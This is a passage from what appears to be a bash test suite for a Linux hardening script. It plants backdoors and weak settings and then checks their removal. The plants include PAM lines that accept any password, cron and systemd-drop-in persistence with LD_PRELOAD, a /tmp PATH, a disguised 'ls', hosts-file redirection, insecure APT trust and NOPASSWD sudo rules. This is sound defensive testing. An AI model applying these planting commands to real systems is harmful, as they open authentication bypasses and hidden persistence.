  sed -i '0,/^auth/s//auth\trequired\tpam_faillock.so preauth deny=5 unlock_time=900\nauth/; s/success=1/success=2/' /etc/pam.d/common-auth; echo 'account required pam_faillock.so' >> /etc/pam.d/common-account
  for _ in 1 2 3 4 5 6; do try_pw bob wrong; done; check "(plant) six wrong passwords do not lock" try_pw bob 'Good!Pass2026x'
  run 'Move the authfail' --apply --only passwords; check "the useless lockout is reported" out 'HIGH.*never reached'
  check "...the right password works" try_pw bob 'Good!Pass2026x'
  for _ in 1 2 3 4 5 6; do try_pw bob wrong; done; check "...and six wrong ones lock now" no try_pw bob 'Good!Pass2026x'
  faillock --user bob --reset; check "...until the reset" try_pw bob 'Good!Pass2026x'
  # a rule in front that jumps over one line only: its number must stay, or any password would do
  cp /tmp/ca /etc/pam.d/common-auth; sed -i '/pam_deny.so/a auth\t[default=die]\tpam_faillock.so authfail deny=5 unlock_time=900' /etc/pam.d/common-auth
  sed -i '0,/^auth/s//auth\trequired\tpam_faillock.so preauth deny=5 unlock_time=900\nauth/; s/success=1/success=2/' /etc/pam.d/common-auth
  sed -i '0,/^auth/s//auth\t[success=1 default=ignore]\tpam_succeed_if.so quiet user ingroup users\nauth/' /etc/pam.d/common-auth; usermod -aG users bob
  check "(plant) a wrong password is refused" no try_pw bob wrong
  run 'Move the authfail' --apply --only passwords; check "...also after the repair, with a jump over one rule" no try_pw bob wrong
  check "...the right one works" try_pw bob 'Good!Pass2026x'; check "...the short jump is unchanged" grep -q 'success=1 default=ignore.*pam_succeed_if' /etc/pam.d/common-auth
  faillock --user bob --reset 2>/dev/null
  ;;
places)   # where malware and settings hide
  conf ssh; mkdir -p /opt/x /etc/lightdm/lightdm.conf.d /etc/systemd/user /usr/lib/systemd/system/ssh.service.d /etc/network/if-up.d /var/lib/misc/.db /usr/share/doc/zz /srv/data
  P() { printf '#!/bin/sh\nsleep 1\n' > "$1"; chmod 755 "$1"; }
  for f in /opt/x/helper /opt/x/drop /opt/x/shopd /usr/local/bin/ls; do P $f; done
  echo '*/5 * * * * root /opt/x/helper' >> /etc/crontab; echo '0 1 * * * rsync -e "ssh -i /root/.ssh/k" a: /b' > /etc/cron.d/sync
  printf '[Service]\nEnvironment=LD_PRELOAD=/opt/x/a.so\nExecStartPost=/opt/x/drop\n' > /usr/lib/systemd/system/ssh.service.d/oom.conf
  printf '#!/bin/sh\n/opt/x/helper &\n' > /etc/network/if-up.d/zz; echo 'PATH=/tmp:$PATH' >> /home/bob/.bashrc
  dpkg-divert --local --rename --divert /usr/bin/tty.real --add /usr/bin/tty >/dev/null; P /usr/bin/tty
  echo '127.0.0.1 shop.corp.local' >> /etc/hosts; echo '6.6.6.6 www.example.org' >> /etc/hosts; printf 'ServerName shop.corp.local\n' > /etc/apache2/conf-enabled/n.conf
  python3 - <<'W'
import struct
d = b"\0" * 60000
open("/var/lib/misc/.db/01.dat", "wb").write(b"RIFF" + struct.pack("<I", 36 + len(d)) + b"WAVEfmt " + struct.pack("<IHHIIHH", 16, 1, 1, 8000, 8000, 1, 8) + b"data" + struct.pack("<I", len(d)) + d)
W
  printf 'a;4111 1111 1111 1111\nb;5500 0000 0000 0004\n' > /srv/data/w.bak; printf 'order 1234 5678 9012 3456\norder 1111 2222 3333 4445\n' > /srv/data/orders.txt
  run 'Comment out|Put the real|Remove |Delete|Disable' --apply --only files,backdoors
  check "a cron job without an ending is found" no grep -qE '^[^#]*/opt/x/helper' /etc/crontab
  check "'ssh -i' in a cron job is harmless" grep -qE '^0 1.*ssh -i' /etc/cron.d/sync
  check "a drop-in that loads a library is cleaned" no grep -qE '^[^#]*(LD_PRELOAD|ExecStartPost)' /usr/lib/systemd/system/ssh.service.d/oom.conf
  check "a network hook that starts a foreign program is removed" no test -e /etc/network/if-up.d/zz
  check "a PATH with /tmp is commented out" no grep -q '^PATH=/tmp' /home/bob/.bashrc
  check "a diverted program is put back" sh -c '! dpkg-divert --list | grep -q "local diversion of /usr/bin/tty " && dpkg -V coreutils | grep -q "bin/tty" && exit 1; test -x /usr/bin/tty && ! head -c2 /usr/bin/tty | grep -q "#!"'
  check "a program that hides 'ls' is removed" no test -e /usr/local/bin/ls
  check "the name of the own web site stays in /etc/hosts" grep -q '^127.0.0.1 shop.corp.local' /etc/hosts; check "...a foreign one does not" no grep -q '^6.6.6.6' /etc/hosts
  check "media with a wrong ending is found" no test -e /var/lib/misc/.db/01.dat
  check "card numbers are found" out 'HIGH.*Private data in /srv/data/w.bak: 2 card'; check "...other long numbers are not" test -e /srv/data/orders.txt
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo restores all of it" sh -c 'grep -q "^\*/5.*/opt/x/helper" /etc/crontab && ls /opt/x/helper /etc/network/if-up.d/zz /usr/local/bin/ls /var/lib/misc/.db/01.dat /srv/data/w.bak /usr/bin/tty.real && dpkg-divert --list | grep -q "local diversion of /usr/bin/tty "'
  rm /usr/local/bin/ls; hash -r   # the false 'ls' is back too
  ( load; MODE=apply; CRITICAL_SERVICES=bind9; mkdir -p /etc/bind; echo 'options { version "none"; allow-transfer { none; }; };' > /etc/bind/named.conf.options
    printf 'zone "a" {\n\tallow-transfer { localnets; 10.0.0.0/8; };\n};\nzone "b" {\n\tallow-transfer { 10.0.0.7; };\n};\n' > /etc/bind/named.conf.local
    named-checkconf() { true; }; ask_yes_no() { [[ "$1" == *"zone transfer"* ]]; }; sec_apps ) >/dev/null 2>&1 </dev/null
  check "no network may copy a DNS zone, a single server may" test "$(grep -c 'allow-transfer { none; }' /etc/bind/named.conf.local) $(grep -c '10.0.0.7' /etc/bind/named.conf.local)" = "1 1"
  # APT, logging, start options, browsers
  printf 'Acquire::AllowInsecureRepositories "yes";\nAcquire::https::Verify-Peer "false";\nAPT::Keep "1";\n' > /etc/apt/apt.conf.d/77x; printf 'Acquire::http::Proxy "http://10.6.6.6:1/";\n' > /etc/apt/apt.conf.d/78p
  echo 'deb [trusted=yes arch=amd64] http://deb.debian.org/debian zz main' > /etc/apt/sources.list.d/t.list; apt-mark hold vim >/dev/null
  run 'insecure APT|this proxy|trust flag|Unhold' --apply --only updates
  check "unsafe APT settings are off" test "$(apt-config dump | grep -cE 'AllowInsecure.*yes|Verify-Peer "false"|10.6.6.6') $(apt-config dump | grep -c '^APT::Keep')" = "0 1"
  check "a source is not trusted blindly" grep -qx 'deb \[arch=amd64\] http://deb.debian.org/debian zz main' /etc/apt/sources.list.d/t.list
  check "vim is not held" test -z "$(apt-mark showhold)"; bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null; check "--undo holds it again" test "$(apt-mark showhold)" = vim
  rm /etc/apt/apt.conf.d/7[78]* /etc/apt/sources.list.d/t.list
  mkdir -p /etc/chromium/policies/managed /etc/firefox/policies; echo '{"SafeBrowsingProtectionLevel": 0, "HomepageLocation": "http://a/"}' > /etc/chromium/policies/managed/z.json
  echo '{"policies": {"PopupBlocking": {"Default": false}, "Preferences": {"browser.safebrowsing.malware.enabled": {"Value": false}}, "Homepage": {"URL": "http://b/"}}}' > /etc/firefox/policies/policies.json
  run 'weak settings|these settings' --apply --only browser
  check "weak Chromium settings are gone" python3 -c 'import json; assert json.load(open("/etc/chromium/policies/managed/z.json")) == {"HomepageLocation": "http://a/"}'
  check "weak Firefox settings are gone" python3 -c 'import json; assert json.load(open("/etc/firefox/policies/policies.json"))["policies"] == {"Preferences": {}, "Homepage": {"URL": "http://b/"}}'
  printf '[XDMCPServer]\nenabled=true\n[Seat:*]\ngreeter-setup-script=/opt/x/helper\n' > /etc/lightdm/lightdm.conf.d/z.conf
  run 'Switch that off|Comment out' --apply --only desktop; check "the login screen is not offered to the network" no grep -qE '^(enabled=true|greeter-setup)' /etc/lightdm/lightdm.conf.d/z.conf
  mkdir -p /etc/default/grub.d; echo 'GRUB_CMDLINE_LINUX="quiet apparmor=0 mitigations=off"' > /etc/default/grub.d/99-x.cfg
  ( load; MODE=apply; pkg_installed() { true; }; ask_yes_no() { [[ "$1" == *start\ menu* ]]; }; update-grub() { true; }; sec_apparmor ) > /tmp/out 2>&1 </dev/null
  check "start options that switch protection off are removed" grep -qx 'GRUB_CMDLINE_LINUX="quiet"' /etc/default/grub.d/99-x.cfg
  ;;
exam)     # legitimate things that look suspicious: the findings of the last examiner
  for u in bob carol 3dlab doris edgar trudy webshop old1 mallory; do id $u >/dev/null 2>&1 || useradd -m -s /bin/bash $u 2>/dev/null || useradd -m --badname -s /bin/bash $u; done
  useradd -r -m -s /bin/bash -u 1777 shopapp; mkdir -p /opt/shop/bin /home/webshop/site /etc/shop /opt/other; chmod 755 /home/webshop; echo hi > /home/webshop/site/index.html
  printf '#!/bin/sh\ntrue\n' | tee /opt/shop/bin/export.sh /opt/other/job.sh >/dev/null; chmod 755 /opt/shop/bin/export.sh /opt/other/job.sh
  printf '10 2 * * * shopapp /opt/shop/bin/export.sh\n20 2 * * * root /opt/other/job.sh\n' > /etc/cron.d/shop; echo '5 5 * * * /bin/true' | crontab -u shopapp -
  printf '[Service]\nUser=shopapp\nExecStart=/usr/bin/python3 /opt/shop/app.py\n' > /etc/systemd/system/shopd.service; echo key > /etc/shop/app.conf; chown shopapp /etc/shop/app.conf; chmod 600 /etc/shop/app.conf
  printf '<VirtualHost *:80>\nDocumentRoot /home/webshop/site\n</VirtualHost>\n' > /etc/apache2/sites-available/shop.conf; ln -s ../sites-available/shop.conf /etc/apache2/sites-enabled/shop.conf
  cat > /tmp/r.html <<'H'
<h2>Critical services</h2><ul><li>SSH</li><li>Apache2</li><li>vsftpd: customers fetch the price list as anonymous, without a password. The staff uses the same server.</li><li>Shop application (shopd)</li></ul>
<h2>Rules</h2><p>The programs of the shop are in /opt/shop. Do not update OpenSSL. The VPN for the branch office ends on this computer, port 51820. All computers use the GNOME desktop. Steam was installed by a former employee.</p>
<h2>Authorized Administrators</h2><pre>
alice (you)
	password: x
</pre><h2>Authorized Users</h2><pre>
bob - front desk
3dlab
doris: tax advisor
edgar, night shift
</pre><h2>Reception</h2><pre>
trudy
</pre><h2>Former employees</h2><pre>
old1
</pre><h2>Shop hours</h2><p>carol helps in the shop on Saturdays. In autumn mallory was asked to leave the shop.</p>
H
  python3 "$HERE/drive.py" '^(?!.*(Reset passwords|dist-upgrade))' -- bash "$S" --no-color --apply --only users,permissions,backdoors --readme /tmp/r.html > /tmp/out 2>&1
  for u in bob 3dlab doris edgar; do check "'$u' with a remark or a digit is an authorized user" sh -c "id $u && ! grep -q 'Unauthorized user found: $u' /tmp/out"; done
  check "names below an unknown heading are kept" id trudy; check "a person whom the text names is kept" id carol; check "a former employee is deleted" no id old1; check "...also one who was asked to leave" no id mallory
  check "a home folder with a web site stays readable" sh -c 'test "$(stat -c %A /home/webshop | cut -c8-10)" = r-x'
  check "a settings file of a service account keeps its owner" test "$(stat -c %U /etc/shop/app.conf)" = shopapp
  check "a job below a folder that the README names stays" grep -q '^10 2.*export.sh' /etc/cron.d/shop; check "...with its script" test -x /opt/shop/bin/export.sh
  check "...another job does not" no grep -q '^20 2' /etc/cron.d/shop; check "the crontab of a service account stays" crontab -l -u shopapp
  load; parse_readme_file /tmp/r.html; MODE=apply
  check "a VPN in the text needs forwarding" forwarding_needed; ( README_TEXT='This computer is not a router.'; check "...'not a router' does not" no forwarding_needed )
  about() { readme_about "$1" $(pkg_stem "$1"); [[ $? == "$2" ]]; }
  for x in gnome-mines=1 steam=2 openssl=0; do check "README about ${x%=*}: ${x#*=}" about "${x%=*}" "${x#*=}"; done
  mkdir -p /etc; cat > /etc/vsftpd.conf <<< $'anonymous_enable=YES\nlocal_enable=YES'
  ( CRITICAL_SERVICES=vsftpd; FTP_MODE=""; ask_yes_no() { [[ "$1" == *vsftpd.conf*anon* ]]; }; sec_apps ) >/tmp/out 2>&1 </dev/null
  check "anonymous FTP stays if the README wants it" test "$(grep -c '^anonymous_enable=YES' /etc/vsftpd.conf) $(grep -c '^anon_upload_enable=NO' /etc/vsftpd.conf)" = "1 1"
  ( README_TEXT=$'Services > vsftpd: every upload needs an account.\nPolicy > An account without a password cannot be used here.'; CRITICAL_SERVICES=vsftpd; FTP_MODE=""; ask_yes_no() { [[ "$1" == *vsftpd.conf*anon* ]]; }; sec_apps ) >/tmp/out 2>&1 </dev/null
  check "...but not because of a sentence about something else" grep -q '^anonymous_enable=NO' /etc/vsftpd.conf
  # package ... rsyslog: the usual line for syslog says "auth.none"
  mkdir -p /etc/rsyslog.d; printf '#auth,authpriv.*\t/var/log/auth.log\n*.*;auth,authpriv.none\t-/var/log/syslog\n' > /etc/rsyslog.d/50-default.conf; : > /etc/rsyslog.conf
  lg() { ( ask_yes_no() { [[ "$1" == *auth.log* ]]; }; sec_logging ) >/tmp/out 2>&1 </dev/null; }
  lg; check "logins that are not written are reported" out 'HIGH.*does not write logins'; rm -f /etc/rsyslog.d/10-ccp-auth.conf
  sed -i 's/^#auth/auth/' /etc/rsyslog.d/50-default.conf; lg; check "...and not when they are" no out 'does not write logins'
  check "a service of their own is found by its name" grep -qi shopd <<< "$CRITICAL_SERVICES"
  sed -i '/\[::\]/d' /etc/nginx/sites-available/default   # no IPv6 here
  printf 'server {\n listen 8099;\n location / { root /etc; }\n location /a { root /srv/a; }\n}\n' > /etc/nginx/conf.d/r.conf
  ( CRITICAL_SERVICES=nginx; ask_yes_no() { [[ "$1" == *Nginx* || "$1" == *var/www/html* ]]; }; sec_apps ) >/dev/null 2>&1 </dev/null
  check "a dangerous Nginx folder in one line is replaced" grep -q 'location / { root /var/www/html; }' /etc/nginx/conf.d/r.conf; check "...only that one" grep -q 'location /a { root /srv/a; }' /etc/nginx/conf.d/r.conf
  ;;
second)   # findings of the second review of the README protection
  load; AUTHORIZED_ADMINS=alice
  t() { README_TEXT="$3"; readme_about "$2" $(pkg_stem "$2"); check "sentence: $3 ($2)" test "${1/$?/}" != "$1"; }
  t 1 wireshark 'Wireshark must be uninstalled.'; t 1 hydra 'Hydra must be purged.'; t 1 anydesk 'AnyDesk must be deleted from this computer.'; t 1 nikto 'Nikto needs to go.'
  t 1 squid 'Squid must be disabled.'; t 1 nginx 'Nginx must be turned off.'; t "1 2" teamviewer 'TeamViewer is not licensed so remove it.'; t "1 2" nmap 'Nmap was used by the former team.'
  t "1 2" john 'Please contact John if you need help.'; t 2 /usr/local/bin/helper 'We found a program at /usr/local/bin/helper. It is not ours.'; t 1 wireshark 'Wireshark must not be installed.'
  t 1 nmap 'Tools such as Nmap or Zenmap are prohibited.'; t 1 23 'Rules > Port 23 must be closed.'; t 1 telnet 'Please remove telnet.'; t "1 2" vsftpd 'The old FTP server vsftpd is no longer needed.'
  t 1 hydra 'Prohibited software > Hydra'; t "1 2" steam 'Steam was installed by a former employee.'; t 1 nmap 'Do not use Nmap.'; t 2 /opt/x/run 'Users reported a strange program in /opt/x/run.'
  t 1 nmap 'Nobody may use Nmap.'; t "1 2" cups 'Printing must stay disabled, so CUPS has to be stopped.'; t 1 nmap 'Get rid of Nmap.'; t "1 2" samba 'Samba was replaced by the new file server.'
  t 0 nmap 'These programs must stay installed: > Nmap'; t 0 nmap 'The administrators use Nmap for the monthly inventory.'; t 0 wireshark-qt 'Wireshark is needed by the network team.'
  t 0 tcpdump 'Do not remove tcpdump.'; t 0 tcpdump 'Tcpdump must not be uninstalled.'; t 0 nmap 'Required software > Nmap'; t 0 /srv/library 'The recordings in /srv/library belong to the station and must not be deleted or changed.'
  t 0 cups 'Printing (CUPS) is used too.'; t 0 /usr/local/sbin/backup 'A nightly backup is made by /usr/local/sbin/backup.'; t 0 openssl 'Do not update OpenSSL.'; t 0 nmap 'Nmap has to remain on this computer.'
  t 2 /opt/shop/bin/x.sh 'The programs of the shop are in /opt/shop.'; t 0 john 'John the Ripper is required for the password check.'; t 0 8080 'The shop uses port 8080.'; t 0 nmap 'Please keep Nmap.'
  t 0 guests 'The tablet has no account; the share must stay readable for guests.'; t 0 redis 'Redis must never be stopped.'; t 0 ettercap 'Ettercap may be used by the teachers.'
  t 2 ettercap 'Software > Ettercap'; t "0 2" nmap 'We use Nmap here, no other scanner is allowed.'; t 2 nmap 'Nmap is a scanner.'
  README_TEXT=""; H='<h2>Authorized Administrators</h2><pre>alice (you)</pre>'
  is2() { [[ "$1" == "$2" ]]; }
  L() { AUTHORIZED_USERS="" CRITICAL_SERVICES="" README_ODD="" README_SVC_ODD=""; printf '%b' "$H$1" > /tmp/r.html; parse_readme_file /tmp/r.html >/dev/null 2>&1; }
  for u in carol erin frank mallory; do useradd -m -s /bin/bash $u; done
  L '<p>Authorized Users: bob, carol and erin</p>'; check "a list with 'and' is read completely" is2 "$AUTHORIZED_USERS" "bob carol erin"
  L '<p>Authorized Users: bob, carol and the new trainer</p>'; check "...what cannot be read is shown" grep -q 'new trainer' <<< "$README_ODD"
  L '<h2>Authorized Users</h2><table><tr><th>Name</th><th>Login</th></tr><tr><td>Robert</td><td>bob</td></tr><tr><td>Caroline</td><td>carol</td></tr></table>'; check "a table with names and logins" is2 "$AUTHORIZED_USERS" "bob carol"
  L '<h2>Authorized Users</h2><pre>\nbob\nfrank - no longer with us\nmallory (remove this account)\n</pre>'; check "people marked as gone are not authorized" is2 "$AUTHORIZED_USERS" "bob"
  L '<h2>Critical Services</h2><ul><li>OpenSSH</li><li>FTP is not used any more</li><li>No web server is needed</li></ul>'; check "a service that is not wanted is not critical" is2 "${CRITICAL_SERVICES,,}" "openssh"
  # one program with several starters: all of them have to go, or SSH does not start again
  conf ssh; mkdir -p /usr/lib/systemd/system/ssh.service.d; printf '#!/bin/sh\ntrue\n' > /usr/local/bin/hk; chmod 755 /usr/local/bin/hk
  printf 'DPkg::Post-Invoke {"/usr/local/bin/hk";};\n#include "/usr/share/misc/apt.inc";\n' > /etc/apt/apt.conf.d/77h; mkdir -p /usr/share/misc; echo 'APT::Update::Pre-Invoke {"/usr/local/bin/hk x";};' > /usr/share/misc/apt.inc
  printf '[Service]\nExecStartPre=/usr/local/bin/hk\nTimeoutStartSec=90\n' > /usr/lib/systemd/system/ssh.service.d/o.conf; echo '* * * * * root /usr/local/bin/hk' > /etc/cron.d/hk
  (exec -a /usr/local/bin/hk sleep 400) & sleep 0.2
  run 'Switch this command off|Remove /usr/local/bin/hk too' --apply --only software; check "the driver is not killed, although its command line names the program" out 'Summary|CRITICAL: [0-9]+ '
  check "the program is gone" no test -e /usr/local/bin/hk; check "...and does not run" no pgrep -xf '/usr/local/bin/hk 400'
  check "no unit starts it any more" no grep -q '^ExecStartPre' /usr/lib/systemd/system/ssh.service.d/o.conf; check "...the rest of the file stays" grep -q '^TimeoutStartSec' /usr/lib/systemd/system/ssh.service.d/o.conf
  check "no cron job" no grep -q '^\*' /etc/cron.d/hk; check "no hook, also not in the included file" no sh -c 'apt-config dump | grep -q bin/hk'
  printf '[Service]\nExecStartPre=/usr/local/bin/gone\n' > /usr/lib/systemd/system/ssh.service.d/o.conf; run NOPE --audit --only backdoors; check "a start command that does not exist is reported" out 'HIGH.*cannot start.*/usr/local/bin/gone'; rm -r /usr/lib/systemd/system/ssh.service.d
  # paths that the README names: no question may remove them silently
  mkdir -p /opt/scan /srv/pub; for f in /opt/scan/nmap /home/bob/.sync.sh /usr/local/bin/rep; do printf '#!/bin/sh\n' > $f; chmod 755 $f; done; echo x > /srv/pub/plan.xlsm; echo x > /srv/pub/other.xlsm; echo l > /srv/pub/list.txt; chmod 666 /srv/pub/list.txt; echo 1 > /srv/pub/x.txt; chmod 666 /srv/pub/x.txt; chmod 777 /usr/local/bin/rep
  echo '5 5 * * * root /usr/local/bin/rep' > /etc/cron.d/rep
  printf '<h2>Critical services</h2><ul><li>SSH</li></ul><h2>Notes</h2><p>The scanner /opt/scan/nmap must stay. The file /srv/pub/plan.xlsm must stay. /home/bob/.sync.sh must not be deleted. Guests write into /srv/pub/list.txt. The report is made by /usr/local/bin/rep every night. backup01 logs in over SSH as root with a key.</p><h2>Authorized Administrators</h2><pre>\nalice (you)\n</pre><h2>Authorized Users</h2><pre>\nbob\ncarol\nerin\nfrank\nmallory\n</pre>' > /tmp/r.html
  python3 "$HERE/drive.py" '^(?!.*(Reset passwords|dist-upgrade))' -- bash "$S" --no-color --apply --only permissions,ssh,files,backdoors --readme /tmp/r.html > /tmp/out 2>&1
  check "files that the README names stay" ls /opt/scan/nmap /home/bob/.sync.sh /srv/pub/plan.xlsm /usr/local/bin/rep; check "...others do not" no test -e /srv/pub/other.xlsm
  check "a file for guests stays writable" test "$(stat -c %a /srv/pub/list.txt)" = 666; check "...another does not" test "$(stat -c %a /srv/pub/x.txt)" = 644
  check "a needed program loses the write right for everybody" test "$(stat -c %a /usr/local/bin/rep)" = 755
  check "the nightly job stays" grep -q '^5 5' /etc/cron.d/rep; check "root can sign in with a key only" grep -qx 'PermitRootLogin prohibit-password' /etc/ssh/sshd_config
  check "a wrong path to the README is an error" no bash "$S" --audit --only kernel --readme /tmp/nothing.html
  # lockout without a line that refuses
  try_pw() { printf '%s\n' "$2" | pamtester login "$1" authenticate >/dev/null 2>&1; }; echo 'bob:Good!Pass2026x' | chpasswd -c SHA512; conf ssh
  sed -i '/pam_deny.so/i auth\t[default=die]\tpam_faillock.so authfail' /etc/pam.d/common-auth; sed -i 's/success=1/success=2/' /etc/pam.d/common-auth; printf 'deny = 5\nunlock_time = 900\nfail_interval = 1\n' > /etc/security/faillock.conf
  for _ in 1 2 3 4 5 6 7; do try_pw bob wrong; done; check "(plant) seven wrong passwords do not lock" try_pw bob 'Good!Pass2026x'
  run "preauth' as the first|fail_interval" --apply --only passwords; faillock --user bob --reset; check "the right password works after the repair" try_pw bob 'Good!Pass2026x'
  for _ in 1 2 3 4 5 6; do try_pw bob wrong; done; check "...six wrong ones lock" no try_pw bob 'Good!Pass2026x'; faillock --user bob --reset; run NOPE --audit --only passwords; check "...the next audit agrees" out 'lockout already configured'
  # an old release that wins, and small letters
  code="$(. /etc/os-release; echo "${UBUNTU_CODENAME:-$VERSION_CODENAME}")"; printf 'package: vim\npin: release a=*\npin-priority: -1\n' > /etc/apt/preferences.d/low; printf 'Package: *\nPin: release a=%s\nPin-Priority: 1001\n' "$code" > /etc/apt/preferences.d/old
  run 'Remove /etc/apt/pref' --apply --only updates; check "pins in small letters and for the old release are removed" no ls /etc/apt/preferences.d/low /etc/apt/preferences.d/old
  run 'Harden LightDM' --apply --only desktop; run 'Harden LightDM' --apply --only desktop; check "LightDM is not hardened twice" out 'LightDM is already hardened'
  # Snap and Flatpak: small stand-ins that keep their list in a file
  printf 'nmap\nsteam\n' > /tmp/snaps; printf 'org.wireshark.Wireshark\ncom.valvesoftware.Steam\n' > /tmp/flats
  printf '#!/bin/sh\n[ "$1" = list ] && { echo Name; cat /tmp/snaps; }\n[ "$1" = remove ] && sed -i "/^$3\\$/d" /tmp/snaps\nexit 0\n' > /usr/local/bin/snap
  printf '#!/bin/sh\n[ "$1" = list ] && cat /tmp/flats\n[ "$1" = uninstall ] && sed -i "/^$4\\$/d" /tmp/flats\nexit 0\n' > /usr/local/bin/flatpak; chmod 755 /usr/local/bin/snap /usr/local/bin/flatpak
  printf 'Authorized Administrators: alice\nAuthorized Users: bob\nThe network team needs nmap. Wireshark is required for the training. Games are not allowed.\n' > /tmp/snap-readme.txt
  run 'Snap|Flatpak' --apply --only software --readme /tmp/snap-readme.txt
  check "Snap and Flatpak programs that the README needs stay, the others go" test "$(cat /tmp/snaps /tmp/flats | xargs)" = "nmap org.wireshark.Wireshark"; grep -iE 'snap|flatpak' /tmp/out | head -12; rm -f /usr/local/bin/snap /usr/local/bin/flatpak
  ;;
proof)   # cases with which an independent check broke an earlier version
  # shellcheck disable=SC1090
  page() { printf '<h2>Critical services</h2><ul>%s</ul><h2>Notes</h2>%s<h2>Authorized Administrators</h2><pre>\nalice (you)\n</pre><h2>Authorized Users</h2><pre>\nbob\n</pre>' "$1" "$2" > /tmp/r.html; }
  all() { python3 "$HERE/drive.py" '^(?!.*(Reset passwords|dist-upgrade))' -- bash "$S" --no-color --apply --only "$1" --readme /tmp/r.html > /tmp/out 2>&1; }
  echo 'alice:Good!Pass2026x' | chpasswd -c SHA512; useradd -m -s /bin/bash jonas
  # lists
  ( load; page '<li>OpenSSH, no root login</li><li>Samba, guests are not allowed</li><li>Apache web server, no PHP needed</li><li>MySQL: not for remote access</li><li>FTP, not used any more</li><li>Nginx - no longer needed</li>' ''; parse_readme_file /tmp/r.html >/dev/null 2>&1; echo "${CRITICAL_SERVICES,,}" > /tmp/svc )
  check "a remark behind a critical service does not cross it out" sh -c 'for s in openssh samba apache mysql; do grep -qw $s /tmp/svc || exit 1; done'; check "...but 'not used any more' does" no grep -qwE 'ftp|nginx' /tmp/svc
  ( load; printf '<h2>Authorized Administrators</h2><pre>alice</pre><h2>Authorized Users</h2><table><tr><th>Name</th><th>Login</th><th>Remark</th></tr><tr><td>Bob</td><td>bob2</td><td>desk</td></tr><tr><td>New</td><td>newguy</td><td></td></tr><tr><td>Jonas</td><td>jonas</td><td>no longer with us</td></tr></table>' > /tmp/t.html; parse_readme_file /tmp/t.html >/dev/null 2>&1; echo "$AUTHORIZED_USERS|$README_ODD" | tr '\n' ' ' > /tmp/usr )
  check "tables: the login column counts, also for new accounts and people who left" grep -q '^bob2 newguy *|.*jonas: no longer' /tmp/usr
  ( load; while IFS='|' read -r x line; do README_TEXT="$line"; readme_root_key; [[ $? == "$x" ]] || echo "$line"; done > /tmp/rootk <<'R'
1|Nobody logs in as root from the network.
1|Root must not log in over SSH.
1|Root login over SSH should be disabled.
1|The root account cannot be used to log in over SSH, use sudo.
1|All administrators must log in with their own account, never as root.
1|Administrators are required to use sudo instead of logging in as root.
1|Direct root logins are against our policy.
1|SSH must be available, root login must be off.
1|SSH is required for all users, but root logins should be denied.
0|backup01 logs in over SSH as root with a key.
0|The backup server connects as root, not with a password, only with a key.
R
  ); check "sentences about root and SSH" no test -s /tmp/rootk
  # rights
  mkdir -p /opt/q /srv/clinic/site /opt/till; printf '#!/bin/sh\ntrue\n' > /opt/q/restart; chmod 755 /opt/q/restart; useradd -r -s /usr/sbin/nologin star
  printf 'jonas ALL=(root) NOPASSWD: ALL\n' > /etc/sudoers.d/j; printf 'star ALL=(root) NOPASSWD: /opt/q/restart\n' > /etc/sudoers.d/s; printf 'bob ALL=(ALL) NOPASSWD: ALL\n' > /etc/sudoers.d/b; chmod 440 /etc/sudoers.d/*
  page '<li>SSH</li>' '<p>Jonas may restart the queue display without a password. Sofia works through an SSH tunnel. Root must not log in over SSH. The programs of the till are in /opt/till. The scanner finds valve01 in the local network.</p>'
  sed -i 's/<pre>\\nbob/<pre>\\nbob\\njonas/; s/^bob$/bob\njonas/' /tmp/r.html; sed -i 's/^#*AllowTcpForwarding.*//; s/^#*PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config
  bash "$S" --no-color --apply --yes --only sudoers,ssh --readme /tmp/r.html > /tmp/out 2>&1 < /dev/null
  check "--yes: a right from the README stays" grep -q 'NOPASSWD: ALL' /etc/sudoers.d/j; check "--yes: the rule of a program's account stays" grep -q NOPASSWD /etc/sudoers.d/s; check "--yes: any other NOPASSWD goes" no grep -q NOPASSWD /etc/sudoers.d/b
  check "tunnels stay possible" no grep -qiE '^AllowTcpForwarding no' /etc/ssh/sshd_config; check "'root must not log in' is an order" grep -qx 'PermitRootLogin no' /etc/ssh/sshd_config; check "...and FIXED is true" no out 'NOT \\(fully|still overrides'
  # malware next to needed things
  for f in sync sync-prune; do printf '#!/bin/sh\ntrue\n' > /usr/local/bin/$f; chmod 755 /usr/local/bin/$f; done; printf '* * * * * root /usr/local/bin/sync\n3 3 * * * root /usr/local/bin/sync-prune\n' > /etc/cron.d/x
  printf 'if [ -x /usr/local/bin/sync ]; then\n  /usr/local/bin/sync &\nfi\nexport GOOD=1\n' > /etc/profile.d/z.sh; mkdir -p /etc/systemd/system/ssh.service.d; printf '[Service]\nExecStart=\nExecStart=/usr/local/bin/sync -D\nRestartSec=3\n' > /etc/systemd/system/ssh.service.d/o.conf
  ( load; detach_program /usr/local/bin/sync ) > /tmp/out 2>&1; check "only the program itself is taken out of cron" sh -c 'grep -q "^3 3.*sync-prune" /etc/cron.d/x && ! grep -q "^\\* .*sync" /etc/cron.d/x'
  check "a login script with if ... fi still works" sh -c 'bash -n /etc/profile.d/z.sh && . /etc/profile.d/z.sh && [ "$GOOD" = 1 ] && ! grep -q bin/sync /etc/profile.d/z.sh'
  ( load; (exec -a '/usr/local/bin/sync-prune' sleep 60) & sleep 0.3; kill_program /usr/local/bin/sync; pgrep -f sync-prune > /tmp/alive ) 2>/dev/null; check "a program with a similar name goes on running" test -s /tmp/alive
  ( load; printf 'if true; then\n  alias su=/tmp/x\nfi\n' > /root/f.sh; comment_hits /root/f.sh '2:x' ) > /tmp/out 2>&1; check "a line is not taken out if the script breaks without it" bash -n /root/f.sh
  # PAM: the refusing line was replaced
  cp /etc/pam.d/common-auth /root/ca; sed -i -E 's/^auth[[:space:]]+requisite[[:space:]]+pam_deny.so/auth sufficient pam_permit.so/' /etc/pam.d/common-auth; echo 'auth sufficient pam_succeed_if.so user = bob' > /etc/pam.d/zz
  check "(plant) any password is accepted" sh -c 'echo wrong | su bob -c "su alice -c true"'
  # programs in one sentence with a prohibition
  cp /tmp/r.html /tmp/r1.html
  page '<li>SSH</li>' '<p>Nmap must stay, all other hacking tools must be removed. Hacking tools are prohibited, with the exception of Hydra.</p>'; cp /tmp/r.html /tmp/r2.html; cp /tmp/r1.html /tmp/r.html; bash "$S" --no-color --apply --yes --only software --readme /tmp/r2.html > /tmp/out 2>&1 < /dev/null
  check "programs in such a sentence are asked about alone" out "WARN.*'hydra' looks prohibited, but the README mentions it"; check "...and stay without an answer" dpkg -s hydra
